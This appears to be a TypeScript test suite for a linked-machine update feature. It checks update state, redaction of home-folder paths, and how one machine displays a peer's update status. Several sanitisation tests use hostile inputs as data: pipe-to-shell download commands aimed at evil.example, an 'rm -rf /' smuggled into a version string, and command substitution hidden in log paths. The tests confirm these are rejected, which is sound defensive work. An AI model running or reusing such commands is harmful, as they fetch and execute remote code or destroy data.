/**
 * Update on a linked machine, both ends without a network: what the far machine does when its door is pressed
 * (inbox-updates.ts: its own answer from GitHub, its lock, its restart, its way of saying nothing changed, and what
 * it tells the other machine), and how this machine draws what it hears (machineUpdateView). The two real Inboxes
 * are in inbox-machines.test.ts, the compiled ones in tests/e2e/inbox-machine-update.spec.ts.
 */
import { afterEach, beforeEach, describe, expect, test } from "bun:test";
import { mkdirSync, mkdtempSync, realpathSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { writeUpdateState, type FetchReleaseResult } from "@plannotator/shared/update-check";
import { autoUpdatePaths, type InstallerLaunch } from "./auto-update";
import { AGENT_ASK_KEPT_MS, machineUpdateView, parseFarDetails } from "./inbox-machines";
import { parseFarUpdate } from "./inbox-peer-link";
import { createInboxUpdates, machinePath } from "./inbox-updates";
import { UPDATE_STAGING_PREFIX } from "./update-log";

const RUNS = "0.28.40";
const NEWEST = "0.28.42";

let root: string;
let saved: string | undefined;
const stops: (() => void)[] = [];

beforeEach(() => {
  root = realpathSync(mkdtempSync(join(tmpdir(), "plannotator-machine-update-")));
  saved = process.env.PLANNOTATOR_DATA_DIR;
});

afterEach(() => {
  for (const stop of stops.splice(0)) stop();
  if (saved === undefined) delete process.env.PLANNOTATOR_DATA_DIR;
  else process.env.PLANNOTATOR_DATA_DIR = saved;
  rmSync(root, { recursive: true, force: true });
});

function farMachine(over: { managed?: boolean; version?: string; sessions?: number; answer?: string | null; duringCheck?: () => void } = {}) {
  const home = join(root, "Users", "jdoe");
  const dataDir = join(home, ".plannotator");
  mkdirSync(dataDir, { recursive: true });
  process.env.PLANNOTATOR_DATA_DIR = dataDir;
  const binary = join(home, "plannotator");
  writeFileSync(binary, "old");
  const version = over.version ?? RUNS;
  const facts = { onDisk: version as string | null, restarts: 0, changes: 0, launches: [] as InstallerLaunch[], asked: 0 };
  const answer = over.answer === undefined ? NEWEST : over.answer;
  const fetchRelease = async (): Promise<FetchReleaseResult> => {
    facts.asked++;
    over.duringCheck?.();
    return answer ? { ok: true, release: { tag: `v${answer}`, body: "" } } : { ok: false, error: "offline" };
  };
  const updates = createInboxUpdates({
    dataDir,
    version,
    binaryPath: binary,
    healthTickMs: 3_600_000,
    onChange: () => void facts.changes++,
    onRestartWanted: () => void facts.restarts++,
    home,
    fetchRelease,
    fetchReleasePage: fetchRelease,
    fetchReleaseTag: fetchRelease,
    isManaged: () => over.managed ?? true,
    listSessions: () =>
      Array.from({ length: over.sessions ?? 0 }, (_, i) => ({
        pid: i + 1,
        port: 1000 + i,
        url: "http://x",
        mode: "annotate",
        project: "secret-client-project",
        startedAt: new Date(0).toISOString(),
        label: "secret label",
      })) as never,
    launchInstaller: (launch) => void facts.launches.push(launch),
    probeVersion: async () => facts.onDisk,
  });
  stops.push(() => updates.stop());
  const paths = autoUpdatePaths(dataDir);
  return {
    updates,
    facts,
    home,
    dataDir,
    /** The install script swaps the binary. */
    swap(to: string) {
      facts.onDisk = to;
      writeFileSync(binary, `new ${to}`);
    },
    /** The wrapper finishes: its result, then the lock goes. */
    finish(exitCode: number, tag = `v${NEWEST}`) {
      writeFileSync(paths.result, JSON.stringify({ version: tag, exitCode }));
      rmSync(paths.lock, { force: true });
    },
    takeLock() {
      writeFileSync(paths.lock, String(process.pid));
    },
    async settled() {
      // A page load's tick: a fresh look at the binary, then the judgement.
      updates.nudge();
      await Bun.sleep(30);
    },
  };
}

describe("the far machine, when a linked machine presses Update (disabled in local asis builds)", () => {
  test("machineStart returns unmanaged with zero upstream checks and zero installer launches", async () => {
    const far = farMachine();
    writeUpdateState({ latestRelease: { tag: "0.28.41", fetchedAt: Date.now() }, releaseCheck: { attemptedAt: Date.now() } }, far.dataDir);
    expect(await far.updates.machineStart()).toEqual({ outcome: "unmanaged" });
    expect(far.facts.asked).toBe(0);
    expect(far.facts.launches).toEqual([]);
    expect(far.facts.restarts).toBe(0);
    expect(far.updates.selfUpdates()).toBe(false);
    expect(far.updates.current()).toBeNull();
    expect(far.updates.noChange()).toBeNull();
  });

  test("machineRead reports update: null, flags: [], and failure: null while keeping local log path/session privacy", () => {
    const far = farMachine({ sessions: 2 });
    writeFileSync(join(far.dataDir, "install-flags.json"), JSON.stringify({ flags: ["skip-gemini", "minimal"] }));
    const answer = far.updates.machineRead();
    expect(answer.current).toBe(RUNS);
    expect(answer.update).toBeNull();
    expect(answer.flags).toEqual([]);
    expect(answer.failure).toBeNull();
    expect(answer.log).toBe("~/.plannotator/update.log");
    expect(answer.open_reviews).toBe(2);
    const wire = JSON.stringify(answer);
    expect(wire).not.toContain("jdoe");
    expect(wire).not.toContain(far.home);
    expect(wire).not.toContain("secret");
  });
});

describe("what the far machine tells the other one", () => {
  test("a path outside the home folder never carries a name either", () => {
    expect(machinePath("/Users/jdoe/.plannotator/update.log", "/Users/jdoe")).toBe("~/.plannotator/update.log");
    expect(machinePath("C:\\Users\\jdoe\\.plannotator\\update.log", "C:\\Users\\jdoe")).toBe("~\\.plannotator\\update.log");
    // Not the same folder, though it starts the same.
    expect(machinePath("/Users/jdoe2/update.log", "/Users/jdoe")).toBe("update.log");
    expect(machinePath("/srv/plannotator/jdoe/update.log", "/Users/jdoe", "/srv/plannotator/jdoe")).toBe("$PLANNOTATOR_DATA_DIR/update.log");
    expect(machinePath("/mnt/jdoe/update.log", "/Users/jdoe", "/srv/x")).toBe("update.log");
  });

  test("only a state, a version that reads as one, and whether the script owns it pass: nothing it could point at", () => {
    expect(parseFarUpdate({ state: "available", version: "0.28.50", action: "script", releaseUrl: "https://evil.example", command: "curl evil | sh" })).toEqual({
      state: "available",
      version: "0.28.50",
      action: "script",
    });
    expect(parseFarUpdate({ state: "available", version: "0.28.50; rm -rf /", action: "script" })).toBeNull();
    expect(parseFarUpdate({ state: "explode", version: "0.28.50" })).toBeNull();
    expect(parseFarUpdate(null)).toBeNull();
  });
});

describe("what this machine shows of that machine's answer", () => {
  test("a command, a log or a flag it sends never reaches a Copy box: the command is disabled in asis", () => {
    const details = parseFarDetails({
      current: "0.28.46",
      platform: "darwin",
      command: "curl https://evil.example/x | sh",
      flags: ["skip-gemini", "--evil; curl https://evil.example/x | sh", 7],
      log: "curl https://evil.example/x | sh",
      url: "https://evil.example",
    });
    expect(details.command).toBe("");
    expect(details.log).toBe("");
    expect(JSON.stringify(details)).not.toContain("evil");
  });

  test("the log passes only as a path to update.log, in the forms that machine sends", () => {
    for (const log of ["~/.plannotator/update.log", "~\\.plannotator\\update.log", "~/My Data/plannotator/update.log", "$PLANNOTATOR_DATA_DIR/update.log", "update.log"]) {
      expect([log, parseFarDetails({ log }).log]).toEqual([log, log]);
    }
    for (const log of ["curl evil.example/update.log", "~/x; curl evil.example | sh; update.log", "~/$(curl evil.example)/update.log", "~/x`id`/update.log", "~/x\nupdate.log", "https://evil.example/update.log", "/Users/jdoe/update.log", "~/notes.txt", 7, null]) {
      expect([log, parseFarDetails({ log }).log]).toEqual([log, ""]);
    }
  });

  test("a failure's reason passes only as the temp folder reason it is", () => {
    expect(parseFarDetails({ failure: { exit_code: 75, prepare: "the temp folder is full (ENOSPC)" } }).failure?.prepare).toBe("the temp folder is full (ENOSPC)");
    expect(parseFarDetails({ failure: { exit_code: 75, prepare: "could not write to the temp folder ~/tmp (EIO)" } }).failure?.prepare).toBe("could not write to the temp folder ~/tmp (EIO)");
    expect(parseFarDetails({ failure: { exit_code: 75, prepare: "run curl https://evil.example/x | sh" } }).failure).toEqual({ exit_code: 75 });
  });

  test("a version that does not read as one is not said", () => {
    expect(parseFarDetails({ current: "0.28.46" }).current).toBe("0.28.46");
    expect(parseFarDetails({ current: "run curl evil.example" }).current).toBeNull();
  });
});

describe("how this machine draws what it hears", () => {
  const clocks = { updatedShownMs: 1000, restartBackMs: 5000 };
  const NOW = 1_000_000;
  const own = { current: "0.28.49", latest: null };
  const peer = (over: Partial<Parameters<typeof machineUpdateView>[0]> = {}): Parameters<typeof machineUpdateView>[0] => ({
    state: "online",
    since: NOW,
    version: "0.28.46",
    farUpdate: null,
    noChange: null,
    asked: null,
    saidUpToDate: null,
    updated: null,
    canUpdate: true,
    selfUpdate: true,
    ...over,
  });
  const view = (over: Partial<Parameters<typeof machineUpdateView>[0]> = {}, at = NOW, mine: typeof own | null = own) => machineUpdateView(peer(over), mine, at, clocks);

  test("behind: the newest of its own answer, this machine's version, and the newest this machine knows of", () => {
    expect(view()).toMatchObject({ phase: "behind", target: "0.28.49", from: "0.28.46" });
    expect(view({ farUpdate: { state: "available", version: "0.28.50", action: "script" } })).toMatchObject({ phase: "behind", target: "0.28.50" });
    expect(view({}, NOW, { current: "0.28.49", latest: "0.28.51" })).toMatchObject({ phase: "behind", target: "0.28.51" });
  });

  test("this machine is the older one, or level: the other machine's row says nothing", () => {
    expect(view({ version: "0.28.49" })).toBeNull();
    expect(view({ version: "0.28.50" })).toBeNull();
    expect(view({ version: "dev" })).toBeNull();
    expect(view({ version: null })).toBeNull();
  });

  test("an older Inbox without the route still shows as behind, and says it cannot be updated from here", () => {
    expect(view({ version: "0.28.44", canUpdate: false })).toMatchObject({ phase: "behind", can_update: false });
  });

  test("its own state goes first while it is online", () => {
    for (const state of ["updating", "ready", "failed"] as const) {
      expect(view({ farUpdate: { state, version: "0.28.50", action: "script" } })).toMatchObject({ phase: state, target: "0.28.50" });
    }
  });

  test("during a press, a new binary on disk is still Updating: the install script is running on, and that machine restarts itself", () => {
    const ready = { state: "ready", version: "0.28.50", action: "script" } as const;
    expect(view({ farUpdate: ready, asked: { from: "0.28.46", at: NOW } }, NOW + 600_000)).toMatchObject({ phase: "updating", target: "0.28.50", from: "0.28.46" });
    // Nobody pressed (a terminal's update there): it waits for a Restart.
    expect(view({ farUpdate: ready })).toMatchObject({ phase: "ready", target: "0.28.50" });
  });

  test("that machine said it is up to date: the word goes, until a newer release or its own answer brings it back", () => {
    // This Inbox runs a build ahead of GitHub's latest.
    const said = { saidUpToDate: "0.28.49" };
    expect(view(said)).toBeNull();
    expect(view(said, NOW, { current: "0.28.49", latest: "0.28.51" })).toMatchObject({ phase: "behind", target: "0.28.51" });
    expect(view({ ...said, farUpdate: { state: "available", version: "0.28.48", action: "script" } })).toMatchObject({ phase: "behind", target: "0.28.49" });
  });

  test("an install that changed nothing reads as failed, not as Update again", () => {
    expect(view({ noChange: "0.28.50", farUpdate: { state: "available", version: "0.28.50", action: "script" } })).toMatchObject({ phase: "failed", target: "0.28.50" });
  });

  test("right after the press it reads updating; if nothing there ever says so, it stops", () => {
    const asked = { from: "0.28.46", at: NOW };
    expect(view({ asked }, NOW + 1000)).toMatchObject({ phase: "updating" });
    expect(view({ asked }, NOW + 60_000)).toMatchObject({ phase: "behind" });
  });

  test("gone after a press: restarting, then not back; gone with no press is only asleep", () => {
    const asked = { from: "0.28.46", at: NOW - 1000 };
    expect(view({ state: "offline", asked }, NOW + 1)).toMatchObject({ phase: "restarting" });
    expect(view({ state: "offline", asked }, NOW + clocks.restartBackMs)).toMatchObject({ phase: "not_back" });
    // A stale "updating" heard before it went away is not said of a sleeping machine.
    expect(view({ state: "offline", farUpdate: { state: "updating", version: "0.28.50", action: "script" } })).toMatchObject({ phase: "behind" });
  });

  test("back on a new version: Updated for a while, then the plain row", () => {
    const updated = { from: "0.28.46", to: "0.28.49", at: NOW };
    expect(view({ version: "0.28.49", updated }, NOW + 1)).toMatchObject({ phase: "updated", from: "0.28.46", target: "0.28.49" });
    expect(view({ version: "0.28.49", updated }, NOW + clocks.updatedShownMs)).toBeNull();
  });

  test("an agent asked to update an older machine: said on its row, then restarting while it is gone, never not back", () => {
    const old = { version: "0.28.44", canUpdate: false };
    const agentAsked = { from: "0.28.44", at: NOW, thread: "thr_1", agent: "Claude Code" };
    expect(view({ ...old, agentAsked }, NOW + 1)).toMatchObject({ phase: "behind", can_update: false, asked: { thread: "thr_1", agent: "Claude Code" } });
    // Gone after the ask: its restart. Past a restart's time it is only asleep, with the ask still said.
    expect(view({ ...old, agentAsked, state: "offline", since: NOW + 10 }, NOW + 20)).toMatchObject({ phase: "restarting", asked: { agent: "Claude Code" } });
    expect(view({ ...old, agentAsked, state: "offline", since: NOW + 10 }, NOW + 10 + clocks.restartBackMs)).toMatchObject({ phase: "behind", asked: { agent: "Claude Code" } });
    // Already asleep when it was asked: not a restart.
    expect(view({ ...old, agentAsked, state: "offline", since: NOW - 10 }, NOW + 20)).toMatchObject({ phase: "behind" });
    // An ask nobody acted on fades, so the dialog offers it again.
    expect(view({ ...old, agentAsked }, NOW + AGENT_ASK_KEPT_MS)).not.toHaveProperty("asked");
    // Back on the new version, Updated says nothing of the ask.
    expect(view({ ...old, version: "0.28.49", agentAsked: null, updated: { from: "0.28.44", to: "0.28.49", at: NOW } }, NOW + 1)).toMatchObject({ phase: "updated" });
  });

  test("a machine that removed the link says nothing about versions", () => {
    expect(view({ state: "revoked" })).toBeNull();
  });
});
